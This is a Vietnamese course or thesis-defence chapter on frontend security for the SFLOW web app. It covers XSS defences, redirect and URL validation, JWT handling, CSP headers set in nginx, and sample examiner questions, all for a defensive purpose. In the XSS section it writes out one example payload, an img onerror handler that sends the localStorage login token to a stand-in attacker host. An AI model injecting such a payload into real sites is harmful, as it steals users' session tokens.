# Chương 15 — Bảo mật phía giao diện

> Ước thời gian học: 1 giờ · Mức cần nắm: **bắt buộc** — câu mở đầu luôn là *"giao diện không phải ranh giới bảo mật; máy chủ mới là"*

## ⚡ Đọc nhanh

- **Giao diện không phải ranh giới bảo mật** — máy chủ kiểm JWT, quyền, doanh nghiệp ở mọi yêu cầu. Giao diện chỉ **giảm bề mặt tấn công** và **không lộ thông tin**.
- **Chống XSS bằng máy**: ESLint cấm mọi cách chèn HTML thô; chữ định dạng dùng `<Trans>`; câu trả lời của AI tự dựng thành React, không thư viện Markdown.
- **Kiểm mọi đầu vào từ địa chỉ trang**: `returnTo`, mã doanh nghiệp, mã đối tượng; chi tiết lỗi không đi qua URL.
- Không gửi JWT tới điểm cuối công khai · chỉ chuyển sang cổng thanh toán `https:` · cắt `opener` của thẻ mới · Web Crypto · ô bẫy chống bot.
- **CSP và các header bảo mật đã đặt ở `nginx.conf` của ảnh giao diện** (từ 29/11/2026) — kiểm 30/11 trên bản thật: 181 tuyến × 4 vai, 0 vi phạm. Còn nới `style-src 'unsafe-inline'` vì antd chèn style lúc chạy.

---

## 📘 Kiến thức nền

### XSS (Cross-Site Scripting)

Kẻ xấu chèn mã JavaScript vào nội dung trang hiển thị (tên đơn vị, ý kiến duyệt, câu trả lời của AI…). Trang chèn nội dung đó như HTML → mã chạy trong phiên của nạn nhân → đọc được mã đăng nhập ở `localStorage`.

> 💡 **Ví dụ:** một nhân viên đặt tên đơn là `<img src=x onerror="fetch('https://xau.com?t='+localStorage['sflow.token'])">`. Trang nào chèn tên đó bằng `innerHTML` → trình duyệt của **quản trị** mở đơn sẽ gửi JWT của quản trị cho kẻ xấu. Ở SFLOW, React hiện nguyên chuỗi đó như **chữ** — không có gì chạy.

React mặc định **thoát ký tự** khi hiển thị chuỗi. Lỗ hổng chỉ mở khi lập trình viên cố ý chèn HTML thô (`dangerouslySetInnerHTML`, `innerHTML`).

### Chuyển hướng mở (open redirect)

Trang nhận địa chỉ đích từ tham số (`?returnTo=`) rồi chuyển tới đó mà không kiểm → kẻ xấu gửi link thật của SFLOW nhưng sau đăng nhập đưa nạn nhân sang trang giả.

### CSP (Content Security Policy)

Tiêu đề máy chủ gửi kèm trang, liệt kê nguồn script / style / ảnh được phép. Dù có lỗi XSS, script lạ không chạy được.

> 💡 **Ví dụ đời thường:** danh sách khách mời ở cửa hội trường — có lọt người lạ vào sảnh (lỗi XSS), bảo vệ vẫn không cho lên sân khấu (script lạ không chạy).

---

## 🔧 Trong SFLOW

### 1. Nguyên tắc nền: chặn ở giao diện chỉ để trải nghiệm

Mọi lớp chặn và hook quyền có dòng cảnh báo trong chú thích, ví dụ: *"⚠ CHỈ ĐỂ TRẢI NGHIỆM — KHÔNG phải cơ chế bảo mật. Gõ thẳng địa chỉ hay gọi API bằng công cụ dòng lệnh vẫn bị máy chủ chặn bằng 403."* Tương tự ở danh mục quyền, mô-đun, hàm giải JWT (không kiểm chữ ký), quy tắc kiểm tệp (chỉ để báo sớm).

### 2. Chống XSS

| Lớp | Cách |
|---|---|
| Luật máy | ESLint cấm `dangerouslySetInnerHTML`, `innerHTML`, `outerHTML`, `document.write`, `eval`, `new Function` |
| Chữ có định dạng | `<Trans components={{ b: <strong/>, i: <em/> }}>` — chỉ hai thẻ được phép, dựng thành React |
| Câu trả lời của AI | Tự tách đoạn / đậm / danh sách / bảng thành React; không ảnh, không liên kết ngoài; không thư viện Markdown (vì hiểu cả HTML thô) |
| Lỗi máy chủ | Chỉ hiện câu trong kho 116 mã hoặc câu máy chủ dưới dạng **chữ** |
| Chi tiết lỗi khi sang trang Trạng thái | Đi bằng `state` của router, **không** qua địa chỉ |
| Lý do về trang đăng nhập | Chỉ nhận hai mã đã biết, không hiện chữ lấy từ địa chỉ |
| Ảnh logo / ảnh đại diện | Hiện qua thẻ `<img>` (trình duyệt không chạy script của SVG trong `<img>`); giao diện kiểm đuôi, kích thước; **làm sạch SVG là việc của máy chủ** (bộ mock đã mô phỏng) |

📂 Xem code: [eslint.config.js](../../../sflow-frontend/eslint.config.js) · [MessageText.tsx](../../../sflow-frontend/src/components/feedback/MessageText.tsx) · [AnswerContent.tsx](../../../sflow-frontend/src/features/assistant/components/chat/AnswerContent.tsx)

### 3. Mã đăng nhập

- Chỉ một tệp đọc / ghi: `lib/store/token.ts`. Gửi bằng tiêu đề `Authorization`, **không cookie** → không có CSRF (tấn công giả mạo yêu cầu qua cookie).
- **Không gửi mã tới điểm cuối công khai** — người đang đăng nhập doanh nghiệp A mở trang đăng nhập doanh nghiệp B thì không gửi mã của A sang B.
- Quyền **không** lấy từ mã đăng nhập mà từ API `me` (chương 07).
- Kết thúc phiên: xoá mã, xoá bộ đệm, chuyển trang cứng.
- **Rủi ro còn lại:** mã ở `localStorage` đọc được bằng JavaScript → phụ thuộc vào việc không có XSS **và** CSP (mục 7).

### 4. Đầu vào từ địa chỉ trang

| Đầu vào | Kiểm |
|---|---|
| `?returnTo=` | Tương đối, một dấu `/`, không `\`, không ký tự điều khiển, cùng tên miền, đúng cây của phiên, không phải trang đăng nhập / trạng thái (`safeReturnTo`) |
| Mã doanh nghiệp `/t/:tenantCode` | `^[a-z0-9][a-z0-9-]{2,29}$` trước khi ghép vào API; sai → "không tìm thấy", không gọi API |
| Tham số đường dẫn | `encodeURIComponent` mọi giá trị |
| Mã đối tượng (`:ticketId`) | `parseId` — sai dạng thì "không tìm thấy" |
| Kết quả thanh toán | **Không** đọc tham số địa chỉ; hỏi máy chủ trạng thái đã ghi từ thông báo có chữ ký của cổng thanh toán |

> 💡 **Ví dụ trang kết quả thanh toán:** kẻ xấu tự gõ `…/pay/result?vnp_ResponseCode=00` (mã "thành công" của VNPay) → giao diện **không tin**, hỏi máy chủ → máy chủ trả "chưa thanh toán" → trang hiện đúng.

📂 Xem code: [utils/url.ts](../../../sflow-frontend/src/utils/url.ts) · [hooks/useTenantCode.ts](../../../sflow-frontend/src/hooks/useTenantCode.ts) · [utils/route/parseId.ts](../../../sflow-frontend/src/utils/route/parseId.ts)

### 5. Điều hướng ra ngoài và thẻ mới

- **Chỉ chuyển sang cổng thanh toán khi địa chỉ là `https:`** — chặn chuỗi `javascript:` hay địa chỉ lạ nếu phản hồi bị sửa giữa đường.
- **Thẻ mở PDF gốc cắt `opener`** (`tab.opener = null`) để trang trong thẻ mới không với ngược về ứng dụng (tabnabbing).
- Câu trả lời trợ lý không có liên kết ra ngoài.

### 6. Các biện pháp khác

| Biện pháp | Ở đâu |
|---|---|
| **Ô bẫy chống bot** ở form tư vấn công khai (ô ẩn mà người thật không điền) | `ContactRequestForm.tsx` |
| **Web Crypto** sinh mật khẩu ban đầu (`crypto.getRandomValues`, không `Math.random`) | `CreateSystemAdminDrawer.tsx` |
| **Không lộ lỗi kỹ thuật**: cấm `console`; `ErrorBoundary` không hiện vết lỗi; trang HTML lỗi của proxy → câu chung | ESLint, `components/feedback/` |
| **Trang thanh toán công khai** không nói hoá đơn có tồn tại hay không khi liên kết sai | `InvoicePaymentPage.tsx` |
| **Khoá mô hình riêng** chỉ hiện dạng che | `LlmKeyPage.tsx` |
| **Mã mock và trang dev không có trong bản dựng** | `vite.config.ts` |
| **Không phát hành bản đồ mã nguồn**; nginx trả 404 cho `*.map` | `vite.config.ts`, `nginx.conf` |
| **Nâng React Router lên 7.18** vì mọi bản 6 có hai lỗ hổng mức trung bình | `package.json` |
| **Ghim phiên bản** thư viện | `package.json` |

### 7. Tiêu đề bảo mật — đặt ở nginx của ảnh giao diện

Vì mã đăng nhập đọc được bằng JavaScript, các tiêu đề sau là **bắt buộc** (thiết kế ở README của `sflow-frontend`). Từ 29/11/2026 `nginx.conf` của ảnh giao diện đặt đủ — nhóm backend thêm khi sửa BE-120:

```text
Content-Security-Policy: default-src 'self'; script-src 'self' https://static.cloudflareinsights.com;
                         style-src 'self' 'unsafe-inline'; font-src 'self'; img-src 'self' data:;
                         connect-src 'self' https://static.cloudflareinsights.com https://cloudflareinsights.com;
                         frame-ancestors 'none'; base-uri 'self'; form-action 'self'
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Referrer-Policy: no-referrer
Strict-Transport-Security: max-age=31536000
```

| Chỉ thị | Vì sao |
|---|---|
| `script-src 'self'` | Chỉ chạy script của chính SFLOW — script chèn qua XSS không chạy |
| `static.cloudflareinsights.com` | Cloudflare tự chèn đoạn đo lượt truy cập (`beacon.min.js`) vào trang đi qua nó — không có trong mã giao diện; nguồn ngoài **duy nhất** được phép |
| `style-src 'unsafe-inline'` | antd 5 chèn `<style>` lúc chạy (bỏ được bằng nonce qua `ConfigProvider csp`, cần máy chủ sinh nonce mỗi lần trả trang) |
| `img-src 'self' data:` | Ảnh xem trước đọc qua data URL |
| `frame-ancestors 'none'` + `X-Frame-Options: DENY` | Không cho trang khác nhúng SFLOW vào khung (chống bấm lừa) — hai cách viết cho trình duyệt mới và cũ |
| `Referrer-Policy: no-referrer` | Mã đặt lại mật khẩu nằm trên địa chỉ trang — không để lộ qua tiêu đề Referer |

> ⚠️ **Bẫy của nginx:** khối `location` nào có `add_header` riêng (ví dụ `Cache-Control`) thì **không kế thừa** `add_header` của khối `server` — nên `nginx.conf` lặp lại năm tiêu đề trong từng `location` đó. Quên lặp là `index.html` mất CSP.

> 🔗 **Phía backend — hiện trạng (kiểm 30/11/2026 trên `sflow.io.vn`):**
> | Đường | Tiêu đề bảo mật nhận được |
> |---|---|
> | `https://sflow.io.vn/` (trang giao diện) | Đủ năm tiêu đề ở trên — do nginx của ảnh giao diện đặt |
> | `https://sflow.io.vn/api/...` | `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY` — Spring Security tự thêm. Phản hồi JSON không cần CSP; HSTS áp cho cả tên miền nhờ trang chính |
>
> Đi **181 tuyến × 4 vai** trên chính bản deploy: **0 vi phạm CSP** trong console; mở tệp PDF nguồn của trợ lý ở thẻ mới (`blob:`) vẫn chạy. Trước đó (28/11) trang giao diện **không có** tiêu đề nào (BE-120) → nhóm backend thêm vào `nginx.conf` ngày 29/11. 📂 [nginx.conf](../../../sflow-frontend/nginx.conf)

Khi bị hỏi: *"CSP đặt ở nginx của ảnh giao diện, đã kiểm trên bản thật không vi phạm. Điểm còn nới là style nội tuyến vì antd chèn style lúc chạy — script lạ vẫn không chạy được."*

### 8. Các lớp phòng thủ

```mermaid
flowchart TB
    subgraph FE["Giao diện — giảm bề mặt tấn công"]
        A1["Không HTML thô (ESLint)"]
        A2["Kiểm đầu vào từ URL"]
        A3["Không gửi JWT tới điểm cuối công khai"]
        A4["Không lộ lỗi kỹ thuật"]
        A5["Ẩn menu / nút theo quyền (trải nghiệm)"]
    end
    subgraph EDGE["Cửa vào — Cloudflare + Traefik + nginx giao diện"]
        B1["HTTPS"]
        B2["CSP, nosniff, HSTS (nginx)"]
    end
    subgraph BE["Máy chủ — ranh giới bảo mật thật"]
        C1["Kiểm JWT mọi yêu cầu"]
        C2["Tra quyền mọi yêu cầu"]
        C3["Doanh nghiệp từ claim, không từ URL"]
        C4["Mỗi doanh nghiệp một CSDL"]
    end
    FE --> EDGE --> BE
```

---

## ⚖️ Vì sao chọn & phương án đã loại

| Chọn | Vì sao | Đánh đổi |
|---|---|---|
| JWT ở `localStorage` + tiêu đề | Không CSRF; đơn giản với SPA cùng tên miền | XSS đọc được mã → bù bằng ESLint cấm HTML thô + CSP (đặt ở nginx của ảnh giao diện) |
| Luật bảo mật do ESLint ép | Không phụ thuộc người soát nhớ | Vài chỗ cần lý do phải tắt luật kèm chú thích |
| Tự dựng định dạng câu trả lời AI | Không đường chèn HTML từ nội dung mô hình | Ít định dạng hơn Markdown đầy đủ |
| Ô bẫy thay CAPTCHA | Không làm phiền, không dịch vụ ngoài | Không chặn được bot tinh vi — có thêm giới hạn tần suất ở máy chủ |

---

## ❓ Hội đồng có thể hỏi

**1. Ẩn nút ở giao diện thì có an toàn không?**
> Không — đó chỉ là trải nghiệm. Mọi điểm cuối của máy chủ kiểm mã đăng nhập và tra quyền ở mỗi yêu cầu; người gọi API bằng công cụ dòng lệnh vẫn nhận 403.

**2. Em chống XSS thế nào?**
> React tự thoát chuỗi; ESLint cấm mọi cách chèn HTML thô và `eval`; chữ định dạng dùng `<Trans>` với đúng hai thẻ; câu trả lời AI tự tách thành React, không thư viện Markdown. Chi tiết lỗi không đi qua URL.

**3. Lưu JWT ở `localStorage` có rủi ro gì?**
> Có XSS thì script đọc được mã. Bù lại không có CSRF. Giảm rủi ro bằng chống XSS ở mã nguồn và CSP — CSP đặt ở nginx của ảnh giao diện, chỉ cho chạy script của chính SFLOW; kiểm trên bản thật 181 tuyến × 4 vai không vi phạm.

**4. Làm sao chống link độc dẫn sang trang giả sau đăng nhập?**
> `safeReturnTo` chỉ nhận đường dẫn tương đối cùng tên miền, nằm trong đúng khu của phiên vừa đăng nhập; còn lại về trang chủ.

**5. Tệp SVG logo có thể chứa script — xử lý chưa?**
> Giao diện hiển thị logo qua `<img>`, trình duyệt không chạy script của SVG trong `<img>`. Việc làm sạch SVG trước khi lưu là trách nhiệm máy chủ; bộ mock đã mô phỏng bước này.

**6. Nếu kẻ xấu chiếm được JWT của một nhân viên thì thiệt hại tới đâu?**
> Tối đa 8 giờ (hạn mã), chỉ trong đúng doanh nghiệp đó, chỉ những gì nhân viên đó có quyền — vì máy chủ tra quyền theo người ở mỗi yêu cầu. Quản trị khoá tài khoản thì lần gọi tiếp theo bị 403 ngay, không đợi mã hết hạn.

---

## 📂 Nguồn trong code

- Luật bảo mật: [eslint.config.js](../../../sflow-frontend/eslint.config.js) · tiêu đề: thiết kế ở [README.md](../../../sflow-frontend/README.md), đặt ở [nginx.conf](../../../sflow-frontend/nginx.conf)
- Mã đăng nhập, lớp gọi API: [lib/store/token.ts](../../../sflow-frontend/src/lib/store/token.ts), [lib/api/](../../../sflow-frontend/src/lib/api)
- Đầu vào từ URL: [utils/url.ts](../../../sflow-frontend/src/utils/url.ts), [utils/route/parseId.ts](../../../sflow-frontend/src/utils/route/parseId.ts)
- Hiển thị an toàn: [components/feedback/](../../../sflow-frontend/src/components/feedback), [features/assistant/components/chat/AnswerContent.tsx](../../../sflow-frontend/src/features/assistant/components/chat/AnswerContent.tsx)
- Thanh toán: [features/platform/api/paymentHttpApi.ts](../../../sflow-frontend/src/features/platform/api/paymentHttpApi.ts)
